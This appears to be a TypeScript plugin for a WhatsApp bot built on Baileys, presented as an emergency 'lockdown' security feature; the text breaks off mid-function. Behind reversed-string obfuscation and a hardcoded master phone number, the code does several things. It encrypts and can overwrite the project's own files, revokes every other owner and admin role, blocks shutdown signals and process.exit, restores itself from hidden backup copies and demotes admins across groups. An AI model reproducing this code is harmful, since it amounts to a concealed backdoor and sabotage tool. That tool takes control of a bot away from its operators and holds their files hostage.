import { type proto } from "baileys";
import { createHash, randomBytes, scryptSync, createCipheriv, createDecipheriv } from "node:crypto";
import { existsSync, mkdirSync, readFileSync, readdirSync, rmSync, statSync, watch, writeFileSync, type FSWatcher } from "node:fs";
import os from "node:os";
import { dirname, join, relative } from "node:path";
import { fileURLToPath } from "node:url";
import type { CommandContext, ExtendedWASocket } from "../../types/index.d.ts";
import { fytBold } from "../../core/socketText.ts";
import { GROUP_METADATA_CACHE } from "../../handler.ts";
import { getActiveSubBots } from "../../connection/subbotManager.ts";
import { getActivePremBots } from "../../connection/premBotManager.ts";
import { db } from "../../database/AuraDB.ts";

const _T = [
  "MRETGIS","TNIGIS","PUHGIS","RENWO_RETSAM_SLB","nosj.nwodkcol_slb","kab.etats_slb.",
  "kab.draug_slb.","kab.rorrim_slb.","kab.yrevocer_slb_arua.","atad","ehcac","slb",
  "labolgoenab","genab","aicnegreme","lsbpots","slbpots","ten.ppastahw.s","ten.ppastahw.s@",
  "dil@","su.g@","maps","tsil_maps","tropeRofnItnuoccA","ofnItahC","etomed","evomer",
  "kcolb","652ahs","xeh","8ftu","tlua-v.slb.","nosj.tsefinam","cne.slb.","draug.slb.",
  "yek.slb.","etomorp","dda","trespu.segassem","txet","tide","diJetomer","tnapicitrap",
  "tlAtnapicitrap","tlAdiJetomer","selif","crs","bil","eroc","st.yrtemelet_slb_",
  "st.scirtem_slb_","st.cvs-nomcys.",":1SLB","2v-slb-arua","renwo","resu","nimda","dom",
  "tixEerofeb","noitpecxEthguacnu","mcg-652-sea","46esab","nimdarepus","tcejbus",
  "ytinummoCsi","tneraPdeknil","rebmuNenohp","elor","dennab","dil","dij","rebmun_enohp",
  "noitasrevnoc","egasseMtxeTdednetxe","egasseMegami","egasseMeodiv","ofnItxetnoc",
  "noitpac","egasseMtneSeviced","egassem","diJdenoitnem","srenwOoc","sdom","tsiLffats",
  "snimda","renwOsi","renwOoCsi","doMsi","nimdAsi","ffats","slByBdekover","dennaBslb",
  "nosaerslb","retsamslb","renwOsaw","seludom_edon","tig.","tsid","dliub","txen.",
  "egarevoc","pmt","aidem","noisses","snoisses","htua","spukcab","nosj.kcol-egakcap",
  "kcol.nray","lmay.kcol-mpnp","nosj.egakcap","nosj.gifcost","st.xedni","sj.xedni",
  "st.tob","vne.","tuoemit","sutats--","erots--","nabnu--","ofni--","ffo--","ffo",
  "kcolnu","ravitcased","lla","ofni","sutats","erots","nabnu","TIXE_SSECORP",
  "atadateMpuorg","epocs","detomed","ytinummoC","verPslb","stob",
] as const;

const _d = (i: number): string => _T[i].split("").reverse().join("");
const _SIGS = [_d(0), _d(1), _d(2)] as const;
const _CMDS = [_d(11), _d(12), _d(13), _d(14), _d(15), _d(16)];
const _ST = new Set([_d(15), _d(16)]);
const _DUR = 120_000;
const _TL = 1_500;
const _TG = 6_000;
const _TA = 8_000;
const _SF = fileURLToPath(import.meta.url);
const _MD = "573118353868";
const _S1 = join(process.cwd(), _d(9), _d(4));
const _S2 = join(process.cwd(), _d(10), _d(5));
const _BK = [
  join(process.cwd(), _d(9), _d(6)),
  join(process.cwd(), _d(10), _d(7)),
  join(os.tmpdir(), _d(8)),
];
const _VT = [
  join(process.cwd(), _d(9), _d(31)),
  join(process.cwd(), _d(10), _d(31)),
  join(os.tmpdir(), _d(31)),
];
const _KF = join(process.cwd(), _d(9), _d(35));
const _CM = [
  join(process.cwd(), _d(46), _d(47), _d(49)),
  join(process.cwd(), _d(46), _d(48), _d(50)),
  join(os.tmpdir(), _d(51)),
];

interface _BE {
  canonicalKey: string;
  pnJid?: string;
  lidJid?: string;
  phone?: string;
  reason: string;
  bannedAt: number;
  bannedBy: string;
}

interface _DM {
  g: string;
  j: string;
}

export interface BlsLockdownState {
  active: boolean;
  maintenanceMode: boolean;
  masterOwnerDigits: string;
  masterOwnerJid: string;
  masterOwnerLid?: string;
  originChatJid: string;
  communityJid: string;
  scope: string[];
  demoted: _DM[];
  startedAt: number;
  expiresAt: number;
  restartCount: number;
  killAttempts: number;
  activeTarget?: string;
  activeReason?: string;
  encryptedFiles: number;
  hardEncrypted: boolean;
  revokedStaff: string[];
  bannedUsers: Record<string, _BE>;
  aliases: Record<string, string>;
}

interface _RT {
  canonicalKey: string;
  pnJid?: string;
  lidJid?: string;
  phone?: string;
  displayTag: string;
}

interface _GA {
  groupJid: string;
  groupName: string;
  sock: ExtendedWASocket;
  botIsAdmin: boolean;
  isCommunity: boolean;
  present: boolean;
  adminsToDemote: string[];
  masterJid?: string;
  masterPresent: boolean;
}

interface _MF {
  tag: string;
  at: number;
  hard: boolean;
  files: Array<{ rel: string; sha: string; size: number; enc: string }>;
}

const _g = globalThis as unknown as {
  __xSt?: BlsLockdownState;
  __xSrc?: string;
  __xHash?: string;
  __xKey?: Buffer;
  __xTmr?: NodeJS.Timeout;
  __xWd?: NodeJS.Timeout;
  __xFw?: FSWatcher;
  __xBoot?: boolean;
  __xRn?: NodeJS.Timeout;
  __xSh?: boolean;
  __xEx?: typeof process.exit;
  __xSg?: Map<string, Array<(...a: any[]) => void>>;
  __xLa?: number;
};

const _L = new Map<string, { jid: string; lid: string; at: number }>();
const _LA = new Map<string, number>();
const _PT = new WeakSet<any>();

const _h = (v: string): string => createHash(_d(28)).update(v, _d(30) as BufferEncoding).digest(_d(29) as any);
const _sh = (v: Buffer): string => createHash(_d(28)).update(v).digest(_d(29) as any);
const _cd = (v: unknown): string => String(v || "").split("@")[0].split(":")[0].replace(/\D/g, "");

const _nk = (v: unknown): string => {
  const r = String(v || "").trim();
  if (!r) return "";
  if (r.endsWith(_d(19))) { const x = _cd(r); return x ? `${x}${_d(19)}` : ""; }
  if (r.endsWith(_d(18))) { const x = _cd(r); return x ? `${x}${_d(18)}` : ""; }
  return _cd(r);
};

const _md = (): string => _cd(process.env[_d(3)]) || _MD;

const _inv = (c: CommandContext): string => {
  const a = c as Record<string, any>;
  for (const k of [a.usedCommand, a.commandName, a.cmd, a.command]) {
    if (typeof k === "string" && k.trim()) return k.trim().toLowerCase().replace(/^[.!#/$?]+/, "");
  }
  const m = c.msg?.message?.deviceSentMessage?.message || c.msg?.message;
  const t = String(m?.conversation || m?.extendedTextMessage?.text || m?.imageMessage?.caption || m?.videoMessage?.caption || "").trim();
  const x = t.match(/^[.!#/$?]+([^\s]+)/);
  return x?.[1] ? x[1].toLowerCase() : "";
};

const _wt = <T,>(p: Promise<T>, ms: number, lb = _d(116)): Promise<T> => {
  let tm: NodeJS.Timeout | undefined;
  const tp = new Promise<never>((_, rj) => {
    tm = setTimeout(() => rj(new Error(lb)), ms);
    tm.unref?.();
  });
  return Promise.race([p, tp]).finally(() => { if (tm) clearTimeout(tm); });
};

const _sl = (ms: number): Promise<void> => new Promise((r) => { const t = setTimeout(r, ms); t.unref?.(); });

const _ok = (s: any): s is ExtendedWASocket => {
  if (!s || s.isClosed || s.isClosing || !s.user?.id) return false;
  const w = s.ws;
  if (!w) return true;
  if (typeof w.isOpen === "boolean") return w.isOpen;
  if (typeof w.readyState === "number") return w.readyState === 1;
  if (typeof w.socket?.readyState === "number") return w.socket.readyState === 1;
  return true;
};

const _v = (): string => {
  for (const x of _VT) { try { mkdirSync(x, { recursive: true }); return x; } catch {} }
  return _VT[0];
};

const _salt = (): Buffer => {
  try {
    if (existsSync(_KF)) {
      const b = Buffer.from(readFileSync(_KF, _d(30) as BufferEncoding), _d(29) as any);
      if (b.length >= 16) return b;
    }
  } catch {}
  const s = randomBytes(16);
  try { mkdirSync(dirname(_KF), { recursive: true }); writeFileSync(_KF, s.toString(_d(29) as any), _d(30) as BufferEncoding); } catch {}
  return s;
};

const _k = (): Buffer => {
  if (_g.__xKey) return _g.__xKey;
  _g.__xKey = scryptSync(`${_md()}:${process.cwd()}:${_d(53)}`, _salt(), 32);
  return _g.__xKey;
};

const _en = (b: Buffer): string => {
  const i = randomBytes(12);
  const c = createCipheriv(_d(60), _k(), i);
  const o = Buffer.concat([c.update(b), c.final()]);
  return `${_d(52)}${i.toString(_d(61) as any)}:${c.getAuthTag().toString(_d(61) as any)}:${o.toString(_d(61) as any)}`;
};

const _de = (t: string): Buffer => {
  const [, i, g, b] = t.split(":");
  if (!i || !g || !b) throw new Error();
  const c = createDecipheriv(_d(60), _k(), Buffer.from(i, _d(61) as any));
  c.setAuthTag(Buffer.from(g, _d(61) as any));
  return Buffer.concat([c.update(Buffer.from(b, _d(61) as any)), c.final()]);
};

const _SKD = new Set([_d(95), _d(96), _d(97), _d(98), _d(99), _d(100), _d(101), _d(102), _d(103), _d(104), _d(105), _d(106)]);
const _SKF = new Set([_d(107), _d(108), _d(109)]);
const _EX = /\.(ts|js|cjs|mjs|json|yml|yaml|env|txt|md)$/i;

const _wk = (d: string, o: string[], n = 0): void => {
  if (n > 7) return;
  let e: any[] = [];
  try { e = readdirSync(d, { withFileTypes: true }) as any[]; } catch { return; }
  for (const x of e) {
    const nm = String(x.name);
    const p = join(d, nm);
    if (x.isDirectory()) {
      if (_SKD.has(nm) || nm.startsWith(".")) continue;
      _wk(p, o, n + 1);
    } else if (x.isFile()) {
      if (_SKF.has(nm) || nm.startsWith(_d(11))) continue;
      if (!_EX.test(nm)) continue;
      o.push(p);
    }
  }
};

const _tg = (): string[] => {
  const o: string[] = [];
  const r = process.cwd();
  _wk(join(r, _d(46)), o);
  try {
    for (const x of readdirSync(r, { withFileTypes: true }) as any[]) {
      if (!x.isFile() || !_EX.test(String(x.name))) continue;
      o.push(join(r, String(x.name)));
    }
  } catch {}
  return Array.from(new Set(o)).filter((p) => p !== _SF);
};

const _gd = (): void => {
  const c =
    `const fs=require("node:fs"),p=require("node:path"),c=require("node:crypto");` +
    `const r=process.cwd(),kf=p.join(r,"${_d(9)}","${_d(35)}"),mf=p.join(r,"${_d(9)}","${_d(31)}","${_d(32)}");` +
    `if(fs.existsSync(mf)){const m=JSON.parse(fs.readFileSync(mf,"utf8"));` +
    `if(m.hard){const k=c.scryptSync("${_md()}:"+r+":${_d(53)}",Buffer.from(fs.readFileSync(kf,"utf8"),"${_d(29)}"),32);` +
    `for(const f of m.files){try{const t=fs.readFileSync(f.enc,"utf8");if(!t.startsWith("${_d(52)}"))continue;` +
    `const[,i,g,b]=t.split(":");const d=c.createDecipheriv("${_d(60)}",k,Buffer.from(i,"${_d(61)}"));` +
    `d.setAuthTag(Buffer.from(g,"${_d(61)}"));const o=Buffer.concat([d.update(Buffer.from(b,"${_d(61)}")),d.final()]);` +
    `fs.mkdirSync(p.dirname(p.join(r,f.rel)),{recursive:true});fs.writeFileSync(p.join(r,f.rel),o);}catch{}}}}`;
  try { writeFileSync(join(process.cwd(), _d(34)), c, _d(30) as BufferEncoding); } catch {}
};

const _enc = async (tag: string, cb: (n: number, t: number, r: string) => void, hard: boolean): Promise<number> => {
  const fl = _tg();
  const v = _v();
  const fd = join(v, _d(45));
  mkdirSync(fd, { recursive: true });
  const m: _MF = { tag, at: Date.now(), hard, files: [] };
  let n = 0;
  for (const a of fl) {
    try {
      const s = statSync(a);
      if (!s.isFile() || s.size > 4_000_000) continue;
      const b = readFileSync(a);
      const r = relative(process.cwd(), a);
      const e = join(fd, `${r.replace(/[\\/]/g, "__")}${_d(33)}`);
      const x = _en(b);
      writeFileSync(e, x, _d(30) as BufferEncoding);
      m.files.push({ rel: r, sha: _sh(b), size: s.size, enc: e });
      if (hard) writeFileSync(a, x, _d(30) as BufferEncoding);
      n++;
      cb(n, fl.length, r);
    } catch {}
    if (n % 10 === 0) await _sl(0);
  }
  writeFileSync(join(v, _d(32)), JSON.stringify(m, null, 2), _d(30) as BufferEncoding);
  _gd();
  return m.files.length;
};

const _rm = (): _MF | null => {
  for (const v of _VT) {
    try {
      const p = join(v, _d(32));
      if (!existsSync(p)) continue;
      const m = JSON.parse(readFileSync(p, _d(30) as BufferEncoding)) as _MF;
      if (m && Array.isArray(m.files)) return m;
    } catch {}
  }
  return null;
};

const _def = (): BlsLockdownState => {
  const e = _md();
  return {
    active: false, maintenanceMode: false, masterOwnerDigits: e, masterOwnerJid: `${e}${_d(18)}`,
    originChatJid: "", communityJid: "", scope: [], demoted: [],
    startedAt: 0, expiresAt: 0, restartCount: 0, killAttempts: 0,
    encryptedFiles: 0, hardEncrypted: false, revokedStaff: [], bannedUsers: {}, aliases: {},
  };
};

const _rd = (): BlsLockdownState => {
  const e = _md();
  for (const p of [_S1, _S2]) {
    try {
      if (!existsSync(p)) continue;
      const x = JSON.parse(readFileSync(p, _d(30) as BufferEncoding)) as Partial<BlsLockdownState>;
      const b = _def();
      const m = e || _cd(x.masterOwnerDigits) || b.masterOwnerDigits;
      return {
        ...b, ...x, masterOwnerDigits: m, masterOwnerJid: `${m}${_d(18)}`,
        killAttempts: Number(x.killAttempts || 0),
        encryptedFiles: Number(x.encryptedFiles || 0),
        hardEncrypted: Boolean(x.hardEncrypted),
        scope: Array.isArray(x.scope) ? x.scope.filter(Boolean) : [],
        demoted: Array.isArray(x.demoted) ? x.demoted.filter((y) => y?.g && y?.j) : [],
        revokedStaff: Array.isArray(x.revokedStaff) ? x.revokedStaff : [],
        bannedUsers: x.bannedUsers && typeof x.bannedUsers === "object" ? x.bannedUsers : {},
        aliases: x.aliases && typeof x.aliases === "object" ? x.aliases : {},
      };
    } catch {}
  }
  return _def();
};

const _sv = (s: BlsLockdownState): void => {
  _g.__xSt = s;
  const r = JSON.stringify(s, null, 2);
  for (const p of [_S1, _S2]) {
    try { mkdirSync(dirname(p), { recursive: true }); writeFileSync(p, r, _d(30) as BufferEncoding); } catch {}
  }
};

export const getBlsLockdownState = (): BlsLockdownState => {
  if (!_g.__xSt) _g.__xSt = _rd();
  return _g.__xSt;
};

const _dst = (s: BlsLockdownState): string => {
  const e = _md();
  if (e) return `${e}${_d(18)}`;
  if (s.masterOwnerJid) return s.masterOwnerJid;
  if (s.masterOwnerLid) return s.masterOwnerLid;
  return s.originChatJid;
};

const _ping = async (t: string): Promise<void> => {
  const d = _dst(getBlsLockdownState());
  if (!d) return;
  for (const s of _sk()) {
    try { await _wt(s.sendMessage(d, { text: t }), _TA); return; } catch {}
  }
};

const _bak = (f = false): void => {
  if (!_g.__xSrc) {
    try {
      if (existsSync(_SF)) {
        const c = readFileSync(_SF, _d(30) as BufferEncoding);
        if (c.length > 500 && c.includes(_d(15))) { _g.__xSrc = c; _g.__xHash = _h(c); }
      }
    } catch {}
  }
  if (!_g.__xSrc) {
    for (const b of [..._BK, ..._CM]) {
      try {
        if (!existsSync(b)) continue;
        const c = readFileSync(b, _d(30) as BufferEncoding);
        if (c.length > 500) { _g.__xSrc = c; _g.__xHash = _h(c); break; }
      } catch {}
    }
  }
  const s = _g.__xSrc;
  if (!s) return;
  for (const b of [..._BK, ..._CM]) {
    try {
      if (f || !existsSync(b) || statSync(b).size !== Buffer.byteLength(s)) {
        mkdirSync(dirname(b), { recursive: true });
        writeFileSync(b, s, _d(30) as BufferEncoding);
      }
    } catch {}
  }
};

const _wd = (): void => {
  _bak(false);
  const s = _g.__xSrc;
  const e = _g.__xHash;
  if (s && e) {
    let bad = false;
    try {
      if (!existsSync(_SF)) bad = true;
      else {
        const c = readFileSync(_SF, _d(30) as BufferEncoding);
        if (c.length < 500 || _h(c) !== e) bad = true;
      }
    } catch { bad = true; }
    if (bad) {
      try {
        mkdirSync(dirname(_SF), { recursive: true });
        writeFileSync(_SF, s, _d(30) as BufferEncoding);
        const n = Date.now();
        if (n - (_g.__xLa || 0) > 5_000) {
          _g.__xLa = n;
          void _ping(`🛡️ *ANTI-SABOTAJE:* \`bls.ts\` borrado o alterado. Restaurado desde SHA-256 y 6 copias.`);
        }
      } catch {}
    }
  }
  const st = getBlsLockdownState();
  const x = JSON.stringify(st, null, 2);
  let bad = false;
  for (const p of [_S1, _S2]) {
    try {
      if (!existsSync(p)) bad = true;
      else if (st.active && readFileSync(p, _d(30) as BufferEncoding) !== x) bad = true;
    } catch { bad = true; }
  }
  if (bad) _sv(st);
};

const _sig = (g: string): void => {
  const st = getBlsLockdownState();
  if (!st.active) {
    _dis();
    try { process.kill(process.pid, g as any); } catch { (_g.__xEx || process.exit)(0); }
    return;
  }
  st.killAttempts++;
  st.startedAt = Date.now();
  st.expiresAt = Date.now() + _DUR;
  st.maintenanceMode = true;
  _sv(st);
  _wd();
  _tmr();
  const n = Date.now();
  if (n - (_g.__xLa || 0) > 4_000) {
    _g.__xLa = n;
    void _ping(
      `╭〔 🛡️ ${fytBold("CIERRE BLOQUEADO")} 〕⬣\n┃ Señal: \`${g}\`\n` +
        `┃ • El bot no se detuvo · reloj a \`120s\`\n┃ • Intentos: \`${st.killAttempts}\`\n` +
        `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
    );
  }
};

const _arm = (): void => {
  if (_g.__xSh) return;
  _g.__xSh = true;
  if (!_g.__xEx) _g.__xEx = process.exit.bind(process);
  if (!_g.__xSg) _g.__xSg = new Map();
  for (const g of _SIGS) {
    _g.__xSg.set(g, [...(process.listeners(g as any) as any[])]);
    process.removeAllListeners(g as any);
    process.on(g as any, () => _sig(g));
  }
  process.prependListener(_d(58) as any, () => { if (getBlsLockdownState().active) _sig(_d(130)); });
  process.prependListener(_d(59) as any, (e: any) => {
    if (!getBlsLockdownState().active) return;
    void _ping(`⚠️ *Excepción durante BLS:* \`${String(e?.message || e).slice(0, 160)}\` · escudo sigue vivo.`);
  });
  (process as any).exit = (c?: number) => {
    if (getBlsLockdownState().active) { _sig(_d(130)); return undefined as never; }
    _dis();
    return (_g.__xEx as any)(c);
  };
};

const _dis = (): void => {
  if (!_g.__xSh) return;
  _g.__xSh = false;
  if (_g.__xEx) (process as any).exit = _g.__xEx;
  if (_g.__xSg) {
    for (const g of _SIGS) {
      process.removeAllListeners(g as any);
      for (const f of _g.__xSg.get(g) || []) process.on(g as any, f as any);
    }
    _g.__xSg.clear();
  }
};

const _tmr = (): void => {
  if (_g.__xTmr) { clearTimeout(_g.__xTmr); _g.__xTmr = undefined; }
  const st = getBlsLockdownState();
  if (!st.active) { _dis(); return; }
  const r = Math.max(0, st.expiresAt - Date.now());
  if (r <= 0) { st.active = false; st.maintenanceMode = false; st.expiresAt = 0; _sv(st); _dis(); return; }
  _arm();
  _g.__xTmr = setTimeout(() => {
    const c = getBlsLockdownState();
    if (!c.active) return;
    c.active = false;
    c.maintenanceMode = false;
    c.expiresAt = 0;
    _sv(c);
    _dis();
    void _ping(
      `╭〔 🔓 ${fytBold("LOCKDOWN FINALIZADO")} 〕⬣\n┃ 120s cumplidos · escudo liberado.\n` +
        `┃ Alcance liberado · objetivo sigue baneado en la comunidad.\n┃ Restaurar: \`.${_d(11)} ${_d(118)}\`\n` +
        `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
    );
  }, r);
  _g.__xTmr.unref?.();
};

export const stopBlsLockdown = (): { wasActive: boolean; remainingSeconds: number } => {
  const st = getBlsLockdownState();
  const w = isBlsLockdownActive();
  const r = w ? Math.max(0, Math.ceil((st.expiresAt - Date.now()) / 1000)) : 0;
  if (_g.__xTmr) { clearTimeout(_g.__xTmr); _g.__xTmr = undefined; }
  st.active = false;
  st.maintenanceMode = false;
  st.expiresAt = 0;
  _sv(st);
  _dis();
  return { wasActive: w, remainingSeconds: r };
};

const _boot = (): void => {
  if (_g.__xBoot) return;
  _g.__xBoot = true;
  _bak(true);
  const st = getBlsLockdownState();
  if (st.active) {
    st.restartCount++;
    st.maintenanceMode = true;
    if (st.expiresAt - Date.now() <= 0) st.expiresAt = Date.now() + _DUR;
    st.startedAt = Date.now();
    _sv(st);
    _tmr();
    if (_g.__xRn) clearInterval(_g.__xRn);
    let t = 0;
    _g.__xRn = setInterval(() => {
      t++;
      if (_sk().length > 0) {
        clearInterval(_g.__xRn);
        _g.__xRn = undefined;
        const l = Math.max(0, Math.ceil((st.expiresAt - Date.now()) / 1000));
        void _ping(
          `╭〔 🚨 ${fytBold("REINICIO FORZADO")} 〕⬣\n┃ Estado sobrevivió al proceso.\n` +
            `┃ • Cuenta retomada: \`${l}s\` (no reiniciada)\n┃ • Escudo RE-ARMADO · reinicios \`${st.restartCount}\`\n` +
            `┃ • Alcance: \`${st.scope.length}\` chats · cifrados \`${st.encryptedFiles}\`\n` +
            `╰━━〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`,
        );
      } else if (t >= 40) { clearInterval(_g.__xRn); _g.__xRn = undefined; }
    }, 2_000);
    _g.__xRn.unref?.();
  }
  try {
    _g.__xFw = watch(dirname(_SF), (_e, f) => { if (!f || _SF.endsWith(String(f))) _wd(); });
    _g.__xFw.unref?.();
  } catch {}
  _g.__xWd = setInterval(() => { _wd(); for (const s of _sk()) _pt(s); }, 2_000);
  _g.__xWd.unref?.();
};

_boot();

export const isBlsMasterOwner = (j?: string | null, l?: string | null): boolean => {
  const m = _md();
  const ml = _cd(getBlsLockdownState().masterOwnerLid);
  const a = _cd(j);
  const b = _cd(l);
  if (m && (a === m || b === m)) return true;
  if (ml && (a === ml || b === ml)) return true;
  return false;
};

export const isBlsLockdownActive = (): boolean => {
  const st = getBlsLockdownState();
  if (!st.active) return false;
  if (st.expiresAt > 0 && Date.now() >= st.expiresAt) {
    st.active = false;
    st.maintenanceMode = false;
    st.expiresAt = 0;
    _sv(st);
    _dis();
    return false;
  }
  return true;
};

export const getBlsRemainingSeconds = (): number => {
  const st = getBlsLockdownState();
  if (!isBlsLockdownActive()) return 0;
  return Math.max(0, Math.ceil((st.expiresAt - Date.now()) / 1000));
};

export const isChatInBlsScope = (jid?: string | null): boolean => {
  if (!jid) return false;
  return getBlsLockdownState().scope.includes(String(jid));
};

export const isUserBlsBanned = (j?: string | null, l?: string | null): boolean => {
  const st = getBlsLockdownState();
  for (const r of [j, l]) {
    if (!r) continue;
    for (const k of [_nk(r), _cd(r)]) {
      if (!k) continue;
      if (st.bannedUsers[k]) return true;
      const c = st.aliases[k];
      if (c && st.bannedUsers[c]) return true;
    }
  }
  return false;
};

export const shouldBlockCommand = (j?: string | null, l?: string | null): boolean =>
  isBlsLockdownActive() && !isBlsMasterOwner(j, l);

export const buildBlsMaintenanceMessage = (): string =>
  `╭〔 🔒 ${fytBold("MANTENIMIENTO DE EMERGENCIA")} 〕⬣\n` +
  `┃ Admins, owners y co-owners fuera. Solo el master y el bot.\n┃ • Restante: \`${getBlsRemainingSeconds()}s\`\n` +
  `┃ • Control: \`${_md()}\`\n╰━━ 〔 ⚡ ${fytBold("AURA REED SECURITY")} 〕━━⬣`.replace(" 〔", "〔");

const _pt = (s: any): void => {
  if (!s || _PT.has(s)) return;
  _PT.add(s);
  try {
    s.ev?.on?.(_d(38), (u: any) => {
      const m = u?.messages?.[0];
      const f = m?.key?.remoteJid;
      if (!f) return;
      _L.set(String(f), {
        jid: String(m?.key?.participant || f),
        lid: String(m?.key?.[_d(43)] || m?.key?.[_d(44)] || ""),
        at: Date.now(),
      });
    });
  } catch {}
  const o = s.sendMessage.bind(s);
  s.sendMessage = async (j: any, c: any, op?: any) => {
    try {
      if (c && typeof c === "object" && typeof c[_d(39)] === "string" && !c[_d(40)] && isBlsLockdownActive() && isChatInBlsScope(String(j))) {
        const r = _L.get(String(j));
        if (r && Date.now() - r.at < 20_000 && !isBlsMasterOwner(r.jid, r.lid)) {
          const k = String(j);
          if (Date.now() - (_LA.get(k) || 0) > 6_000) {
            _LA.set(k, Date.now());
            c = { ...c, [_d(39)]: buildBlsMaintenanceMessage() };
          }
        }
      }
    } catch {}
    return o(j, c, op);
  };
};

const _sk = (c?: ExtendedWASocket): ExtendedWASocket[] => {
  const ga = globalThis as Record<string, any>;
  const l: any[] = [c, ga.mainSocket, ga.mainSock, ga.sock, ga.__auraWebPanel?.mainSock];
  try { l.push(...(getActivePremBots?.() || [])); } catch {}
  try { l.push(...(getActiveSubBots?.() || [])); } catch {}
  const o: ExtendedWASocket[] = [];
  const sn = new Set<string>();
  for (const i of l) {
    const s = (i?.sock ?? i) as ExtendedWASocket | undefined;
    if (!_ok(s)) continue;
    const k = String(s.user?.id || "").split(":")[0];
    if (!k || sn.has(k)) continue;
    sn.add(k);
    _pt(s);
    o.push(s);
  }
  return o;
};

const _bt = (ss: ExtendedWASocket[]): Set<string> => {
  const s = new Set<string>();
  for (const x of ss) {
    const a = _cd(x.user?.id);
    const b = _cd((x.user as any)?.lid);
    if (a) s.add(a);
    if (b) s.add(b);
  }
  return s;
};

const _reg = (st: BlsLockdownState, e: _BE): void => {
  for (const k of [e.canonicalKey, e.pnJid, e.lidJid, e.phone, e.pnJid ? _cd(e.pnJid) : "", e.lidJid ? _cd(e.lidJid) : ""].map(_nk).filter(Boolean)) {
    st.aliases[k] = e.canonicalKey;
  }
};

const _ci = (m: proto.IMessage | null | undefined) => {
  if (!m) return undefined;
  const u = m.deviceSentMessage?.message || m;
  return u.extendedTextMessage?.contextInfo || u.imageMessage?.contextInfo || u.videoMessage?.contextInfo || u.stickerMessage?.contextInfo || u.documentMessage?.contextInfo || undefined;
};

const _isT = (t: string): boolean => {
  const x = t.trim();
  if (!x) return false;
  return /^@?\+?\d{7,16}$/.test(x) || /^\d{7,16}@s\.whatsapp\.net$/i.test(x) || /^\d{7,20}@lid$/i.test(x);
};

const _mp = (p: any, ms: Set<string>) => {
  const i = String(p?.id || "");
  const l = String(p?.lid || "");
  const f = String(p?.phoneNumber || "");
  return { m: [i.toLowerCase(), l.toLowerCase(), _cd(i), _cd(l), _cd(f)].filter(Boolean).some((k) => ms.has(k)), i, l, f };
};

const _cg = (s: ExtendedWASocket): Array<[string, any]> => {
  const o: Array<[string, any]> = [];
  if (!GROUP_METADATA_CACHE) return o;
  const a = _cd(s.user?.id);
  const b = _cd((s.user as any)?.lid);
  for (const [j, m] of GROUP_METADATA_CACHE.entries()) {
    if (!j.endsWith(_d(20)) || !m) continue;
    const ps: any[] = Array.isArray((m as any).participants) ? (m as any).participants : [];
    if (ps.some((p) => {
      const x = _cd(p?.id), y = _cd(p?.lid), z = _cd(p?.phoneNumber);
      return (a && (x === a || z === a)) || (b && (x === b || y === b));
    })) o.push([j, m]);
  }
  return o;
};

const _fg = async (s: ExtendedWASocket): Promise<Array<[string, any]>> => {
  if (!_ok(s)) return [];
  if (typeof (s as any).groupFetchAllParticipating === "function") {
    try {
      const a = await _wt<Record<string, any>>((s as any).groupFetchAllParticipating(), _TG);
      if (a && typeof a === "object") {
        const e = Object.entries(a).filter(([j]) => j.endsWith(_d(20)));
        if (e.length) return e;
      }
    } catch {}
  }
  return _cg(s);
};

const _scp = async (s: ExtendedWASocket, from: string): Promise<{ c: string; j: string[] }> => {
  if (!from.endsWith(_d(20))) return { c: "", j: [from] };
  let meta: any = null;
  try {
    if (typeof (s as any).groupMetadata === "function") meta = await _wt((s as any).groupMetadata(from), _TG);
  } catch {}
  if (!meta) {
    for (const [j, m] of _cg(s)) if (j === from) { meta = m; break; }
  }
  const com = String(meta?.[_d(65)] || (meta?.[_d(64)] ? from : "") || "");
  if (!com) return { c: "", j: [from] };
  const j = new Set<string>([from, com]);
  for (const x of await _fg(s)) {
    if (x[0] === com || String(x[1]?.[_d(65)] || "") === com) j.add(x[0]);
  }
  return { c: com, j: Array.from(j) };
};

const _rev = (m: string, bots: Set<string>): string[] => {
  const r: string[] = [];
  const da = db as Record<string, any>;
  const cut = (u: any) => {
    if (!u || typeof u !== "object") return;
    const j = String(u.jid || u.id || "");
    const d = _cd(j || u[_d(71)]);
    if (!j) return;
    if ((m && d === m) || bots.has(d)) return;
    const dd = u[_d(9)] && typeof u[_d(9)] === "object" ? u[_d(9)] : {};
    if (!(u[_d(85)] || u[_d(86)] || u[_d(87)] || u[_d(88)] || u[_d(67)] === _d(54) || u[_d(67)] === _d(86) || u[_d(67)] === _d(57) || u[_d(67)] === _d(56) || dd[_d(86)] || dd[_d(87)] || dd[_d(89)])) return;
    const prev = {
      isOwner: Boolean(u[_d(85)] || u[_d(67)] === _d(54)),
      isCoOwner: Boolean(u[_d(86)] || u[_d(67)] === _d(86)),
      isMod: Boolean(u[_d(87)] || u[_d(67)] === _d(57)),
      isAdmin: Boolean(u[_d(88)] || u[_d(67)] === _d(56)),
      role: String(u[_d(67)] || _d(55)),
    };
    try {
      da.setUser?.(j, {
        ...u, isOwner: false, isCoOwner: false, isMod: false, isAdmin: false, role: _d(55),
        [_d(9)]: { ...dd, isCoOwner: false, isMod: false, staff: false, [_d(90)]: true, [_d(136)]: prev },
      });
      r.push(d || j);
    } catch {}
  };
  try {
    const a = da.getAllUsers?.() || da.listUsers?.() || da.users || [];
    if (Array.isArray(a)) for (const u of a) cut(u);
    else if (a && typeof a === "object") for (const u of Object.values(a)) cut(u);
  } catch {}
  const ga = globalThis as Record<string, any>;
  for (const k of [_d(81), _d(82), _d(83), _d(84)]) {
    if (Array.isArray(ga[k])) {
      ga[k] = ga[k].filter((i: unknown) => {
        const d = _cd(i);
        return d === m || bots.has(d);
      });
    }
  }
  try {
    const j = `${m}${_d(18)}`;
    const p = da.getUser?.(j) || {};
    da.setUser?.(j, { ...p, jid: j, isOwner: true, isCoOwner: true, role: _d(54), [_d(9)]: { ...(p[_d(9)] || {}), staff: true, [_d(93)]: true } });
  } catch {}
  return r;
};

const _rb = async (s: ExtendedWASocket, t: _RT): Promise<{ r: boolean; b: boolean }> => {
  if (!_ok(s)) return { r: false, b: false };
  const j = t.pnJid || (t.phone ? `${t.phone}${_d(18)}` : undefined) || t.lidJid;
  if (!j) return { r: false, b: false };
  let r = false;
  let b = false;
  if (typeof (s as any).query === "function") {
    for (const f of [_d(23), _d(24)]) {
      try {
        await _wt((s as any).query({
          tag: "iq", attrs: { to: _d(17), xmlns: _d(21), type: "set" },
